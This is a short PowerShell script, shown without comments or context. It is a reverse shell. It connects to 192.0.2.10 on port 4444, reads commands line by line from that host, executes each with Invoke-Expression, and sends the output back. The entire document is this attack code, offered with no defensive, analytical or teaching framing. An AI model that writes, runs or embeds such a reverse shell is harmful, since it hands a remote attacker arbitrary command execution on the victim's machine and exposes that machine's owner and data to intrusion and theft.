$c = New-Object Net.Sockets.TcpClient('192.0.2.10', 4444)
$s = $c.GetStream()
$r = New-Object IO.StreamReader($s)
$w = New-Object IO.StreamWriter($s)
while ($true) {
    $l = $r.ReadLine()
    if ($null -eq $l) { break }
    $o = iex $l 2>&1 | Out-String
    $w.WriteLine($o)
    $w.Flush()
}
